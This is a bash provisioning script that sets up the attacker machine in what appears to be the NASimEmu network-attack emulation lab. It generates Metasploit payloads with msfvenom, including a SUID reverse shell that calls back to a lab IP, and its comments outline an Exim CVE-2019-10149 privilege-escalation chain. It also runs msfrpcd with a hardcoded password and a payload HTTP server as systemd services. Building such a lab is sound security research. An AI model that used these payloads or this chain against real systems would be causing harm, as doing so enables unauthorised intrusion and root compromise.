#!/bin/bash

echo "Bootstrapping attacker"
sudo systemctl stop NetworkManager.service

# The lab has no internet between subnets, so the payloads pulled onto the
# targets are generated once here and served from the attacker instead of a
# public URL.
PAYLOAD_DIR=/opt/payloads
mkdir -p "$PAYLOAD_DIR"

# Windows meterpreter payload the wp_ninja exploit pulls onto the target
# (bind_tcp on 4444, matching exploit_wp_ninja).
msfvenom -p windows/meterpreter/bind_tcp LPORT=4444 -f exe -o "$PAYLOAD_DIR/windows_bind_meterpreter_4444.exe"

# x64 reverse shell for the Exim CVE-2019-10149 privesc. The emulation wrapper
# downloads this to the target, SMTP-injects ${run{}} to make it SUID root,
# then executes it -- it connects back to a multi/handler on the attacker
# (see privesc_exim_deliver_message). LHOST is hardcoded to the lab's attacker
# IP; LPORT 8183 avoids collisions with the apport (8181) and windscribe (8182)
# reverse handlers.
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.0.100 LPORT=8183 PrependSetuid=true PrependSetgid=true -f elf -o "$PAYLOAD_DIR/linux_x64_reverse_shell_8183.elf"

# --- Reboot-persistent services via systemd --------------------------------
# msfrpcd and the payload HTTP server used to be started inline and persisted
# with @reboot cron. Cron did not reliably survive a halt/up cycle and gives no
# crash supervision, so they run as supervised systemd units (Restart=always)
# instead. msfrpcd runs in the foreground (-f) so systemd can supervise it.
cat > /etc/systemd/system/nasim-msfrpcd.service <<'UNIT'
[Unit]
Description=NASimEmu Metasploit RPC daemon
After=network.target

[Service]
Type=simple
User=vagrant
ExecStart=/usr/bin/msfrpcd -P msfpassword -f
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
UNIT

cat > /etc/systemd/system/nasim-payload-http.service <<'UNIT'
[Unit]
Description=NASimEmu payload HTTP server
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 -m http.server 8000 --bind 0.0.0.0 --directory /opt/payloads
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
UNIT

# Inter-subnet routes are not persistent on Linux (plain `route add`), so re-run
# the existing route script at every boot, once eth1 has its lab IP.
cat > /etc/systemd/system/nasim-routes.service <<'UNIT'
[Unit]
Description=NASimEmu inter-subnet routes
After=network.target

[Service]
Type=oneshot
RemainAfterExit=yes
ExecStart=/bin/sh -c 'for i in $(seq 1 30); do ip -4 addr show eth1 2>/dev/null | grep -q 192.168.0.100 && break; sleep 1; done; /usr/bin/python3 /vagrant/setup-network.py -subnetid 0'

[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable --now nasim-msfrpcd.service nasim-payload-http.service nasim-routes.service

sudo apt update
sudo apt install -y lynx # lynx is a useful tool for debugging http servers
echo "accept_all_cookies=on" >> /home/vagrant/.lynxrc

# partial search in console...
echo 'autoload -U up-line-or-beginning-search' >> ~/.zshrc
echo 'autoload -U down-line-or-beginning-search' >> ~/.zshrc
echo 'zle -N up-line-or-beginning-search' >> ~/.zshrc
echo 'zle -N down-line-or-beginning-search' >> ~/.zshrc
echo 'bindkey "$key[Up]" up-line-or-beginning-search' >> ~/.zshrc
echo 'bindkey "$key[Down]" down-line-or-beginning-search' >> ~/.zshrc
